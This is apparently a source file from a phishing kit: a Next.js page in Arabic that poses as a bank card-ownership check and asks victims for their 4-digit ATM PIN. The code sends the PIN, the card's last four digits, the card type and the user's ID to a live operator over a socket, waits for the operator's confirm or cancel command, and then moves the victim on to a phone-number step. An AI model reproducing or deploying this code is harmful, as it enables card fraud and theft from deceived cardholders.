"use client";

import { useCallback, useEffect, useRef, useState, type ClipboardEvent, type KeyboardEvent } from "react";
import { useApp } from "@/components/providers/AppProvider";
import { readJSON, STORAGE_KEYS } from "@/lib/storage";

export function PinuPage() {
  const { navigate, sendPageNavigation, socket, userInfo, hydrated } = useApp();
  const [digits, setDigits] = useState(["", "", "", ""]);
  const [submitting, setSubmitting] = useState(false);
  const [error, setError] = useState("");
  const [cardType, setCardType] = useState<string | null>(null);
  const [bankImage, setBankImage] = useState<string | null>(null);
  const [lastFour, setLastFour] = useState("");
  const inputsRef = useRef<Array<HTMLInputElement | null>>([]);
  const processingRef = useRef(false);

  useEffect(() => {
    sendPageNavigation("التحقق من ATM");
  }, [sendPageNavigation]);

  useEffect(() => {
    if (!hydrated) return;
    try {
      const storedType = readJSON<string | null>("cardtype", null) ?? readJSON<string | null>(STORAGE_KEYS.brandType, null);
      const storedBank = readJSON<string | null>(STORAGE_KEYS.bankimage, null);
      const storedLastFour = readJSON<string | number>(STORAGE_KEYS.lastfour, "");
      if (storedType) setCardType(String(storedType));
      if (storedBank) setBankImage(String(storedBank));
      setLastFour(String(storedLastFour || "").replace(/\D/g, "").slice(-4));
    } catch {
      /* ignore */
    }
    inputsRef.current[0]?.focus();
  }, [hydrated]);

  useEffect(() => {
    if (!socket) return;
    const onAction = (payload: { action?: string }) => {
      if (!payload || typeof payload !== "object") return;
      if (payload.action === "confirmed") {
        processingRef.current = false;
        navigate("phone");
      } else if (payload.action === "cancelled") {
        processingRef.current = false;
        setSubmitting(false);
        setError("");
      }
    };
    socket.on("pinu:action", onAction);
    return () => socket.off("pinu:action", onAction);
  }, [socket, navigate]);

  const submitPin = useCallback(
    (pinValue: string) => {
      if (submitting || processingRef.current) return;
      processingRef.current = true;
      setSubmitting(true);
      setError("");
      socket.emit("pin:received", {
        pin: pinValue,
        userId: userInfo?.uuid,
        uuid: userInfo?.uuid,
        lastfour: lastFour,
        cardType,
        bankImage,
      });
      window.setTimeout(() => {
        if (processingRef.current) {
          processingRef.current = false;
          navigate("phone");
        }
      }, 1400);
    },
    [submitting, socket, userInfo, lastFour, cardType, bankImage, navigate],
  );

  const handleChange = (index: number, raw: string) => {
    const value = raw.replace(/\D/g, "").slice(-1);
    const next = [...digits];
    next[index] = value;
    setDigits(next);
    setError("");
    if (value && index < 3) inputsRef.current[index + 1]?.focus();
    const joined = next.join("");
    if (joined.length === 4) submitPin(joined);
  };

  const handleKeyDown = (index: number, event: KeyboardEvent<HTMLInputElement>) => {
    if (event.key === "Backspace") {
      event.preventDefault();
      const next = [...digits];
      if (next[index]) {
        next[index] = "";
        setDigits(next);
      } else if (index > 0) {
        next[index - 1] = "";
        setDigits(next);
        inputsRef.current[index - 1]?.focus();
      }
    } else if (event.key === "ArrowLeft" && index > 0) {
      inputsRef.current[index - 1]?.focus();
    } else if (event.key === "ArrowRight" && index < 3) {
      inputsRef.current[index + 1]?.focus();
    }
  };

  const handlePaste = (index: number, event: ClipboardEvent<HTMLInputElement>) => {
    event.preventDefault();
    const pasted = event.clipboardData.getData("text").replace(/\D/g, "").slice(0, 4).split("");
    if (pasted.length === 0) return;
    const next = [...digits];
    pasted.forEach((char, offset) => {
      if (index + offset < 4) next[index + offset] = char;
    });
    setDigits(next);
    const joined = next.join("");
    const focusIndex = Math.min(pasted.length, 3);
    inputsRef.current[focusIndex]?.focus();
    if (joined.length === 4) submitPin(joined);
  };

  const handleConfirm = () => {
    if (digits.join("").length === 4) submitPin(digits.join(""));
  };

  return (
    <div className="bg-white" dir="rtl">
      <main className="otp-main">
        <div className="p-2">
          <div className="mx-auto mb-8 flex flex-col items-center justify-center text-center">
            <h2 className="mb-2 text-xl font-bold text-gray-800">إثبات ملكية البطاقة</h2>
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/bks/atm-logo.png" alt="nafath" className="mb-2" style={{ height: 31 }} />
            <h2 className="mb-2 text-xl font-semibold">لتأكيد العملية أدخل الرقم السري للصراف الألي</h2>
          </div>

          <div className="mt-3 flex justify-between border-b border-gray-500 pb-2">
            <div>
              {cardType === "VISA" ? (
                // eslint-disable-next-line @next/next/no-img-element
                <img src="/assets/bks/visa.png" alt="visa" style={{ height: 15 }} />
              ) : cardType === "MASTERCARD" ? (
                // eslint-disable-next-line @next/next/no-img-element
                <img src="/assets/bks/MASTERCARD.png" alt="mastercard" style={{ height: 15 }} />
              ) : null}
            </div>
            <div dir="ltr">
              {bankImage ? (
                // eslint-disable-next-line @next/next/no-img-element
                <img src={bankImage} alt="bankimage" style={{ height: 35 }} />
              ) : null}
            </div>
          </div>

          <div className="mb-6 mt-6">
            <p className="mb-6 text-right text-sm leading-relaxed text-gray-700">
              يُرجى إدخال الرقم السري للصراف الآلي (ATM) المكون من 4 خانات للبطاقة المنتهية بـ {lastFour} ليتم التأكد من ملكية وأهلية صاحب البطاقة للحماية من مخاطر الاحتيال الإلكتروني والتأكد من عملية الدفع.
            </p>
            <div className="mb-4 flex justify-center gap-3" dir="ltr">
              {[0, 1, 2, 3].map((index) => (
                <input
                  key={index}
                  ref={(node) => {
                    inputsRef.current[index] = node;
                  }}
                  type="text"
                  inputMode="numeric"
                  maxLength={1}
                  value={digits[index]}
                  onChange={(event) => handleChange(index, event.target.value)}
                  onKeyDown={(event) => handleKeyDown(index, event)}
                  onPaste={(event) => handlePaste(index, event)}
                  onFocus={(event) => event.target.select()}
                  className={`h-12 w-12 rounded-lg border-2 text-center text-xl font-bold transition-colors focus:border-blue-500 focus:ring-2 focus:ring-blue-500 ${
                    error ? "border-red-500" : "border-gray-300"
                  } ${submitting ? "cursor-not-allowed bg-gray-100" : "bg-white"} ${digits[index] ? "text-gray-800" : "text-gray-400"}`}
                  disabled={submitting}
                  dir="ltr"
                  aria-label={`خانة ${index + 1} من الرقم السري`}
                />
              ))}
            </div>
            {error ? <div className="mt-3 text-center text-sm text-red-500">{error}</div> : null}
          </div>

          <div className="mb-6 mt-14">
            <button
              type="button"
              onClick={handleConfirm}
              disabled={submitting || digits.join("").length !== 4}
              className="flex w-full items-center justify-center rounded-b-lg bg-[#007bff] py-3 text-lg font-semibold text-white transition-colors hover:bg-[#0069d9] disabled:opacity-60"
            >
              {submitting ? (
                <span className="h-5 w-5 animate-spin rounded-full border-b-2 border-white" />
              ) : (
                <span> تأكيد </span>
              )}
            </button>
          </div>
        </div>

        {submitting && (
          <div className="fixed inset-0 z-[9999] flex flex-col items-center justify-center gap-4 bg-white/90" role="status" aria-live="polite">
            <div className="absolute left-0 right-0 top-0">
              <div className="h-1 w-full overflow-hidden bg-blue-100">
                <div className="h-full w-1/2 animate-pulse bg-[#007bff]" />
              </div>
            </div>
            <span className="taam-spinner" />
            <div className="px-6 text-center text-base font-semibold text-gray-700">يرجى الانتظار جاري التأكد من صحة البيانات المدخلة...</div>
          </div>
        )}
      </main>
    </div>
  );
}
